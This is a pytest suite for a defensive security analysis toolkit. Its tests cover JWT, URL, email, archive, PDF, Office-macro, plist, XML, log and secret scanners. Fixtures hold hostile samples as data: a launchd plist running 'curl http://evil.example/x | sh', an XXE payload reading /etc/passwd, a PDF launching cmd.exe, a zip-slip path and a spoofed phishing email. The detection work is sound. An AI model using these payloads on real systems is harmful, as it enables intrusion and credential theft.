from __future__ import annotations

import asyncio
import base64
import io
import json
import plistlib
import sqlite3
import zipfile
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from app.core.errors import ValidationAppError
from app.execution.context import ExecutionContext
from app.execution.native import EXECUTORS
from app.execution.native.cryptotools import (
    certificate_chain_validate,
    csr_inspect,
    ssh_key_inspect,
)
from app.execution.native.files import scan_secrets, secret_scan, strings_extractor
from app.execution.native.forensics import (
    analyze_access_log,
    analyze_auth_log,
    analyze_email,
    archive_inspect,
    email_header_analyze,
    entropy_map,
    extract_iocs,
    ioc_extract,
    log_analyzer,
    office_macro_scan,
    pdf_inspect,
    plist_inspect,
    sqlite_inspect,
    xml_entity_scan,
)
from app.execution.native.passwords import analyze_password_list, password_list_audit
from app.execution.native.recon import (
    classify_cipher,
    parse_dmarc,
    parse_spf,
    port_reference,
    subnet_calculator,
)
from app.execution.native.vuln import (
    calculate_cvss3_vector,
    cvss_calculator,
    parse_epss_payload,
    parse_nvd_vulnerabilities,
)
from app.execution.native.websurface import (
    analyze_forms,
    inspect_jwt,
    jwt_inspect,
    url_analyzer,
)
from app.tools.registry import TOOLS, get_tool
from app.tools.validation import normalize_params


def run(coroutine):
    return asyncio.run(coroutine)


def context(tool_id: str, params: dict | None = None, path: Path | None = None, tmp_path: Path | None = None) -> ExecutionContext:
    definition = get_tool(tool_id)
    assert definition is not None
    return ExecutionContext(
        job_id="test-job",
        tool=definition,
        params=params or {},
        target=None,
        user_id="test-user",
        workdir=tmp_path or Path("/tmp"),
        file_path=path,
    )


def write(tmp_path: Path, name: str, content: bytes) -> Path:
    path = tmp_path / name
    path.write_bytes(content)
    return path


# ------------------------------------------------------------------ registry


def test_registry_contains_the_new_tool_set() -> None:
    assert len(TOOLS) == 61
    ids = [tool.id for tool in TOOLS]
    assert len(ids) == len(set(ids))
    new_ids = {
        "subnet-calculator", "port-reference", "dns-security-audit", "dns-zone-transfer",
        "tls-cipher-audit", "jwt-inspect", "url-analyzer", "http-methods", "cors-audit",
        "path-discovery", "security-txt", "html-form-audit", "cve-search",
        "cvss-calculator", "epss-lookup", "email-header-analyze", "archive-inspect",
        "sqlite-inspect", "office-macro-scan", "pdf-inspect", "ioc-extract",
        "entropy-map", "log-analyzer", "plist-inspect", "xml-entity-scan",
        "password-list-audit", "csr-inspect", "ssh-key-inspect",
        "certificate-chain-validate", "secret-scan", "strings-extractor",
    }
    assert new_ids <= set(ids)
    for tool_id in new_ids:
        tool = get_tool(tool_id)
        assert tool is not None
        assert tool.runtime == "native"
        assert tool.executor in EXECUTORS
        assert tool.docs


def test_new_tools_are_seeded_and_listed(user_client: dict) -> None:
    client: TestClient = user_client["client"]
    response = client.get("/api/v1/tools", params={"search": "jwt"})
    assert response.status_code == 200
    assert any(item["id"] == "jwt-inspect" for item in response.json())


# --------------------------------------------------------------------- recon


def test_subnet_calculator(tmp_path: Path) -> None:
    result = run(subnet_calculator(context("subnet-calculator", {"cidr": "192.168.10.0/24"}, tmp_path=tmp_path)))
    assert result.summary["usable_hosts"] == 254
    assert result.summary["first_usable"] == "192.168.10.1"
    assert result.summary["broadcast_address"] == "192.168.10.255"
    assert result.summary["is_private"] is True


def test_port_reference_flags_sensitive_services(tmp_path: Path) -> None:
    result = run(port_reference(context("port-reference", {"ports": "22,3389,6379"}, tmp_path=tmp_path)))
    assert result.summary["count"] == 3
    titles = [item["title"] for item in result.findings]
    assert any("6379" in title for title in titles)


def test_dns_record_parsers() -> None:
    spf = parse_spf('"v=spf1 include:_spf.example.com include:mail.example.com -all"')
    assert spf["all_qualifier"] == "-"
    assert spf["lookup_count"] == 2
    dmarc = parse_dmarc('"v=DMARC1; p=reject; rua=mailto:dmarc@example.org"')
    assert dmarc["p"] == "reject"
    assert dmarc["rua"] == "mailto:dmarc@example.org"


def test_weak_cipher_classification() -> None:
    assert classify_cipher("TLS_RSA_WITH_3DES_EDE_CBC_SHA")
    assert classify_cipher("TLS_AES_128_GCM_SHA256") is None


# --------------------------------------------------------------- web surface


def _jwt(header: dict, payload: dict, signature: str = "") -> str:
    def encode(value: dict) -> str:
        return base64.urlsafe_b64encode(json.dumps(value).encode()).decode().rstrip("=")

    return f"{encode(header)}.{encode(payload)}.{signature}"


def test_jwt_inspector_flags_none_algorithm(tmp_path: Path) -> None:
    token = _jwt({"alg": "none", "typ": "JWT"}, {"sub": "123", "role": "admin"})
    decoded = inspect_jwt(token)
    assert decoded["algorithm"] == "none"
    result = run(jwt_inspect(context("jwt-inspect", {"token": token}, tmp_path=tmp_path)))
    titles = [item["title"] for item in result.findings]
    assert any("none" in title for title in titles)
    assert any("expiration" in title for title in titles)


def test_jwt_inspector_rejects_malformed_tokens() -> None:
    with pytest.raises(Exception):
        inspect_jwt("not-a-jwt")


def test_url_analyzer_flags_obfuscation(tmp_path: Path) -> None:
    target = "http://user:pass@xn--pple-43d.com:8443/login?next=http://evil.example/payload.exe"
    result = run(url_analyzer(context("url-analyzer", {"url": target}, tmp_path=tmp_path)))
    indicators = result.summary["indicators"]
    assert "Punycode hostname" in indicators
    assert "Embedded credentials" in indicators
    assert "Non-standard port" in indicators
    assert result.summary["punycode"] is True


def test_form_analysis_detects_get_password_and_missing_csrf() -> None:
    html = """
    <html><body>
    <form action="/login" method="get">
      <input type="text" name="user">
      <input type="password" name="password">
    </form>
    <form action="http://other.example/collect" method="post">
      <input type="password" name="secret">
      <input type="hidden" name="csrf_token" value="x">
    </form>
    </body></html>
    """
    forms = analyze_forms(html, "https://lab.local/login")
    assert len(forms) == 2
    assert forms[0]["method"] == "get" and forms[0]["has_password"]
    assert forms[0]["has_csrf_token"] is False
    assert forms[1]["external_action"] is True


# ---------------------------------------------------------- vulnerability


def test_cvss31_scores_match_first_reference_vectors() -> None:
    critical = calculate_cvss3_vector("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H")
    assert critical["base_score"] == 9.8
    assert critical["severity"] == "critical"
    xss = calculate_cvss3_vector("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N")
    assert xss["base_score"] == 6.1
    assert xss["severity"] == "medium"
    none = calculate_cvss3_vector("CVSS:3.1/AV:L/AC:H/PR:H/UI:R/S:U/C:N/I:N/A:N")
    assert none["base_score"] == 0.0
    assert none["severity"] == "none"


def test_cvss_calculator_rejects_unsupported_vectors(tmp_path: Path) -> None:
    with pytest.raises(Exception):
        run(cvss_calculator(context("cvss-calculator", {"vector": "CVSS:4.0/AV:N"}, tmp_path=tmp_path)))
    with pytest.raises(ValueError):
        calculate_cvss3_vector("CVSS:3.1/AV:N/AC:L")


def test_nvd_and_epss_payload_parsing() -> None:
    nvd = {
        "vulnerabilities": [
            {
                "cve": {
                    "id": "CVE-2021-44228",
                    "descriptions": [{"lang": "en", "value": "Log4Shell"}],
                    "metrics": {"cvssMetricV31": [{"cvssData": {"baseScore": 10.0, "baseSeverity": "CRITICAL"}}]},
                }
            }
        ]
    }
    parsed = parse_nvd_vulnerabilities(nvd)
    assert parsed[0]["id"] == "CVE-2021-44228"
    assert parsed[0]["severity"] == "critical"
    assert parsed[0]["cvss_score"] == 10.0

    epss = parse_epss_payload(
        {"data": [{"cve": "CVE-2021-44228", "epss": "0.944", "percentile": "0.999", "date": "2026-12-01"}]},
        "cve-2021-44228",
    )
    assert epss is not None
    assert epss["epss"] == 0.944


# ----------------------------------------------------------------- forensics


def _email_bytes() -> bytes:
    return (
        b'From: "Security Team" <security@paypa1.com>\r\n'
        b"Return-Path: <bounce@evil.example>\r\n"
        b"Reply-To: helpdesk@evil.example\r\n"
        b"To: analyst@example.org\r\n"
        b"Subject: Invoice attached\r\n"
        b"Date: Mon, 1 Dec 2026 10:00:00 +0000\r\n"
        b"Message-ID: <abc@paypa1.com>\r\n"
        b"Authentication-Results: mx.example; spf=fail; dkim=none; dmarc=fail\r\n"
        b"MIME-Version: 1.0\r\n"
        b'Content-Type: multipart/mixed; boundary="BOUND"\r\n'
        b"\r\n--BOUND\r\nContent-Type: text/plain\r\n\r\n"
        b"Please review http://192.0.2.10/login immediately.\r\n"
        b"\r\n--BOUND\r\nContent-Type: application/octet-stream\r\n"
        b'Content-Disposition: attachment; filename="invoice.exe"\r\n\r\nMZfake\r\n'
        b"--BOUND--\r\n"
    )


def test_email_analysis_detects_spoofing_and_attachments() -> None:
    analysis = analyze_email(_email_bytes())
    assert analysis["from"]["address"] == "security@paypa1.com"
    assert analysis["attachments"][0]["extension"] == ".exe"
    assert analysis["suspicious_urls"]
    assert any(item["mechanism"] == "spf" and item["result"] == "fail" for item in analysis["authentication_results"])


def test_email_executor_findings(tmp_path: Path) -> None:
    path = write(tmp_path, "sample.eml", _email_bytes())
    result = run(email_header_analyze(context("email-header-analyze", {"file_id": "x"}, path, tmp_path)))
    titles = [item["title"] for item in result.findings]
    assert any("SPF" in title for title in titles)
    assert any("attachment" in title.lower() for title in titles)
    assert any("Envelope sender" in title for title in titles)


def test_archive_inspector_flags_zip_slip(tmp_path: Path) -> None:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("../evil.exe", b"MZ")
        archive.writestr("docs/readme.txt", b"hello")
    path = write(tmp_path, "sample.zip", buffer.getvalue())
    result = run(archive_inspect(context("archive-inspect", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["entry_count"] == 2
    assert any("path traversal" in item["title"].lower() for item in result.findings)


def test_sqlite_inspector_is_read_only_and_flags_sensitive_columns(tmp_path: Path) -> None:
    path = tmp_path / "app.db"
    connection = sqlite3.connect(path)
    connection.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT, password_hash TEXT)")
    connection.execute("INSERT INTO users (email, password_hash) VALUES ('a@example.org', 'hash')")
    connection.commit()
    connection.close()
    result = run(sqlite_inspect(context("sqlite-inspect", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["table_count"] == 1
    assert result.summary["tables"][0]["row_count"] == 1
    assert any("Sensitive columns" in item["title"] for item in result.findings)
    # The read-only connection must never create journal/WAL side files.
    assert not (tmp_path / "app.db-wal").exists()


def test_office_macro_scanner(tmp_path: Path) -> None:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("[Content_Types].xml", "<Types/>")
        archive.writestr("word/vbaProject.bin", b"macro")
        archive.writestr(
            "word/_rels/document.xml.rels",
            '<Relationships><Relationship Id="r1" Type="t" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>',
        )
        archive.writestr("word/embeddings/oleObject1.bin", b"ole")
    path = write(tmp_path, "sample.docx", buffer.getvalue())
    result = run(office_macro_scan(context("office-macro-scan", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["macros"] == ["word/vbaProject.bin"]
    assert result.summary["external_targets"] == ["http://evil.example/t.dotm"]
    titles = [item["title"] for item in result.findings]
    assert any("VBA" in title for title in titles)


def test_pdf_inspector(tmp_path: Path) -> None:
    pdf = (
        b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (alert(1)) >> "
        b"/Launch << /F (cmd.exe) >> /EmbeddedFile 2 0 R /URI (http://evil.example) >> endobj\n"
    )
    path = write(tmp_path, "sample.pdf", pdf)
    result = run(pdf_inspect(context("pdf-inspect", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["version"] == "1.7"
    assert any("JavaScript" in item["title"] for item in result.findings)
    assert any("Launch" in item["title"] for item in result.findings)
    assert any("embedded" in item["title"].lower() for item in result.findings)


def test_ioc_extraction_defangs_results() -> None:
    text = (
        "Contact admin@example.org or visit https://evil.example/path. "
        "C2 at 203.0.113.9. Hash 5f4dcc3b5aa765d61d8327deb882cf99. CVE-2021-44228."
    )
    iocs = extract_iocs(text)
    assert "https://evil.example/path" in iocs["urls"]
    assert "203.0.113.9" in iocs["ipv4"]
    assert "5f4dcc3b5aa765d61d8327deb882cf99" in iocs["md5"]
    assert "CVE-2021-44228" in iocs["cves"]
    assert "admin@example.org" in iocs["emails"]


def test_ioc_executor(tmp_path: Path) -> None:
    path = write(tmp_path, "iocs.txt", b"visit https://evil.example/x from 198.51.100.7")
    result = run(ioc_extract(context("ioc-extract", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["counts"]["urls"] == 1


def test_entropy_map_detects_random_content(tmp_path: Path) -> None:
    import os

    path = write(tmp_path, "random.bin", os.urandom(16384))
    result = run(entropy_map(context("entropy-map", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["entropy"] > 7.0
    assert result.summary["high_entropy_chunks"] > 0


def test_access_and_auth_log_analyzers() -> None:
    access = "\n".join(
        f'203.0.113.5 - - [01/Dec/2026:10:00:{index:02d} +0000] "GET /.env HTTP/1.1" 401 12 "-" "sqlmap/1.8"'
        for index in range(25)
    )
    parsed = analyze_access_log(access)
    assert parsed["entries"] == 25
    assert parsed["auth_failures"][0] == ("203.0.113.5", 25)
    assert parsed["scanner_requests"] == 25
    assert any("authentication failures" in item["title"] for item in parsed["findings"])
    assert any("sensitive paths" in item["title"] for item in parsed["findings"])

    auth = "\n".join(
        f"Dec  1 10:00:00 host sshd[1]: Failed password for invalid user admin from 198.51.100.9 port 4000 ssh2"
        for _ in range(12)
    )
    parsed_auth = analyze_auth_log(auth)
    assert parsed_auth["failed_attempts"] == 12
    assert any("brute-force" in item["title"] for item in parsed_auth["findings"])


def test_log_executor(tmp_path: Path) -> None:
    log = "\n".join(
        f'198.51.100.2 - - [01/Dec/2026:10:00:00 +0000] "GET /admin HTTP/1.1" 404 0 "-" "Nikto"'
        for _ in range(3)
    )
    path = write(tmp_path, "access.log", log.encode())
    result = run(log_analyzer(context("log-analyzer", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["format"] == "access"
    assert result.summary["entries"] == 3


def test_plist_inspector_flags_launchd_persistence(tmp_path: Path) -> None:
    payload = plistlib.dumps(
        {
            "Label": "com.example.agent",
            "ProgramArguments": ["/bin/sh", "-c", "curl http://evil.example/x | sh"],
            "RunAtLoad": True,
            "KeepAlive": True,
            "APIKey": "secret-value",
        }
    )
    path = write(tmp_path, "agent.plist", payload)
    result = run(plist_inspect(context("plist-inspect", {"file_id": "x"}, path, tmp_path)))
    titles = [item["title"] for item in result.findings]
    assert any("shell" in title.lower() for title in titles)
    assert any("persistence" in title.lower() for title in titles)
    assert any("Credential" in title for title in titles)


def test_xml_entity_scan_detects_xxe(tmp_path: Path) -> None:
    payload = b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'
    path = write(tmp_path, "sample.xml", payload)
    result = run(xml_entity_scan(context("xml-entity-scan", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["external_entities"] == 1
    assert any("external entity" in item["title"] for item in result.findings)


# --------------------------------------------------------------- passwords


def test_password_list_audit_masks_values(tmp_path: Path) -> None:
    path = write(tmp_path, "list.txt", b"password\nPassword\npassword\n123456\nshort\ncorrect horse battery staple\n")
    result = run(password_list_audit(context("password-list-audit", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["entries"] == 6
    assert result.summary["duplicates"] >= 1
    assert result.summary["common_count"] >= 2
    assert "correct horse battery staple" not in json.dumps(result.summary)


def test_password_list_stats() -> None:
    stats = analyze_password_list(["password", "password", "abc", "correct horse battery staple"])
    assert stats["entries"] == 4
    assert stats["unique"] == 3
    assert stats["duplicates"] == 1
    assert stats["common_count"] == 2


# ------------------------------------------------------------- cryptography


def test_csr_inspector_verifies_signature(tmp_path: Path) -> None:
    from datetime import datetime, timedelta, timezone

    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.x509.oid import NameOID

    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    csr = (
        x509.CertificateSigningRequestBuilder()
        .subject_name(x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "lab.sudodesk.dev")]))
        .add_extension(x509.SubjectAlternativeName([x509.DNSName("lab.sudodesk.dev")]), critical=False)
        .sign(key, hashes.SHA256())
    )
    pem = csr.public_bytes(serialization.Encoding.PEM).decode()
    result = run(csr_inspect(context("csr-inspect", {"pem": pem}, tmp_path=tmp_path)))
    assert result.summary["signature_valid"] is True
    assert result.summary["common_name"] == "lab.sudodesk.dev"
    assert result.summary["san"] == ["lab.sudodesk.dev"]


def test_certificate_chain_validator(tmp_path: Path) -> None:
    from datetime import datetime, timedelta, timezone

    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.x509.oid import NameOID

    now = datetime.now(timezone.utc)
    root_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    root_name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "SudoDesk Test Root")])
    root = (
        x509.CertificateBuilder()
        .subject_name(root_name)
        .issuer_name(root_name)
        .public_key(root_key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - timedelta(days=1))
        .not_valid_after(now + timedelta(days=365))
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .sign(root_key, hashes.SHA256())
    )
    leaf_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    leaf = (
        x509.CertificateBuilder()
        .subject_name(x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "lab.sudodesk.dev")]))
        .issuer_name(root_name)
        .public_key(leaf_key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - timedelta(days=1))
        .not_valid_after(now + timedelta(days=90))
        .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
        .sign(root_key, hashes.SHA256())
    )
    bundle = leaf.public_bytes(serialization.Encoding.PEM) + root.public_bytes(serialization.Encoding.PEM)
    result = run(
        certificate_chain_validate(
            context("certificate-chain-validate", {"pem": bundle.decode()}, tmp_path=tmp_path)
        )
    )
    assert result.summary["certificate_count"] == 2
    assert result.summary["links"][0]["signature_valid"] is True
    assert result.summary["links"][0]["issuer_matches"] is True


def test_ssh_key_inspector(tmp_path: Path) -> None:
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import ed25519

    key = ed25519.Ed25519PrivateKey.generate()
    pem = key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.OpenSSH,
        serialization.NoEncryption(),
    )
    path = write(tmp_path, "id_ed25519", pem)
    result = run(ssh_key_inspect(context("ssh-key-inspect", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["private"] is True
    assert result.summary["fingerprint"].startswith("SHA256:")
    assert any("Private key material" in item["title"] for item in result.findings)


# ------------------------------------------------------------ file analysis


def test_secret_scanner_masks_values() -> None:
    text = (
        "aws_key = AKIAABCDEFGHIJKLMNOP\n"
        "-----BEGIN RSA PRIVATE KEY-----\n"
        "password = 'supersecret123'\n"
    )
    matches = scan_secrets(text)
    names = {match["pattern"] for match in matches}
    assert "AWS access key ID" in names
    assert "Private key block" in names
    assert "Generic secret assignment" in names
    serialized = json.dumps(matches)
    assert "AKIAABCDEFGHIJKLMNOP" not in serialized
    assert "supersecret123" not in serialized


def test_secret_scan_executor(tmp_path: Path) -> None:
    path = write(tmp_path, "config.env", b"AWS_ACCESS_KEY_ID=AKIAABCDEFGHIJKLMNOP\n")
    result = run(secret_scan(context("secret-scan", {"file_id": "x"}, path, tmp_path)))
    assert result.summary["match_count"] >= 1


def test_strings_extractor_ascii_and_utf16(tmp_path: Path) -> None:
    payload = b"short\nhello world this is ascii\n" + "wide string value".encode("utf-16le")
    path = write(tmp_path, "strings.bin", payload)
    result = run(
        strings_extractor(
            context("strings-extractor", {"file_id": "x", "min_length": 6, "encoding": "both", "max_results": 100}, path, tmp_path)
        )
    )
    values = [item["value"] for item in result.summary["strings"]]
    assert any("hello world" in value for value in values)
    assert any("wide string" in value for value in values)


# ----------------------------------------------------------------- validation


def test_file_requirement_is_generalized() -> None:
    with pytest.raises(ValidationAppError):
        normalize_params(get_tool("archive-inspect"), {})
    with pytest.raises(ValidationAppError):
        normalize_params(get_tool("csr-inspect"), {"pem": "not a csr"})
    with pytest.raises(ValidationAppError):
        normalize_params(get_tool("epss-lookup"), {"cve_id": "nope"})
    cleaned = normalize_params(get_tool("cvss-calculator"), {"vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"})
    assert cleaned["vector"].startswith("CVSS:3.1")


def test_new_tool_job_runs_end_to_end(user_client: dict) -> None:
    client: TestClient = user_client["client"]
    response = client.post(
        "/api/v1/jobs",
        json={
            "tool_id": "cvss-calculator",
            "params": {"vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
        },
    )
    assert response.status_code == 201, response.text
    body = response.json()
    assert body["status"] == "completed"
    assert body["summary"]["base_score"] == 9.8


def test_file_tool_job_runs_end_to_end(user_client: dict) -> None:
    client: TestClient = user_client["client"]
    upload = client.post(
        "/api/v1/files",
        files={"file": ("config.env", b"AWS_ACCESS_KEY_ID=AKIAABCDEFGHIJKLMNOP\n", "text/plain")},
    )
    assert upload.status_code == 201, upload.text
    file_id = upload.json()["id"]
    response = client.post(
        "/api/v1/jobs",
        json={"tool_id": "secret-scan", "params": {"file_id": file_id}},
    )
    assert response.status_code == 201, response.text
    body = response.json()
    assert body["status"] == "completed"
    assert body["summary"]["match_count"] >= 1


def test_dns_zone_transfer_success_and_refusal(monkeypatch, tmp_path: Path) -> None:
    from app.execution.native import recon

    monkeypatch.setattr(
        recon,
        "_attempt_zone_transfer",
        lambda domain, nameserver: ["example.lab. 3600 IN A 10.0.0.5"],
    )
    success = run(
        recon.dns_zone_transfer(
            context(
                "dns-zone-transfer",
                {"domain": "example.lab", "nameserver": "10.0.0.53"},
                tmp_path=tmp_path,
            )
        )
    )
    assert success.summary["transferred"] is True
    assert success.summary["records"] == 1
    assert any("zone transfer permitted" in item["title"].lower() for item in success.findings)

    class TransferError(Exception):
        pass

    def refuse(domain: str, nameserver: str) -> list[str]:
        raise TransferError("refused")

    monkeypatch.setattr(recon, "_attempt_zone_transfer", refuse)
    refused = run(
        recon.dns_zone_transfer(
            context(
                "dns-zone-transfer",
                {"domain": "example.lab", "nameserver": "10.0.0.53"},
                tmp_path=tmp_path,
            )
        )
    )
    assert refused.summary["transferred"] is False
    assert refused.findings == []
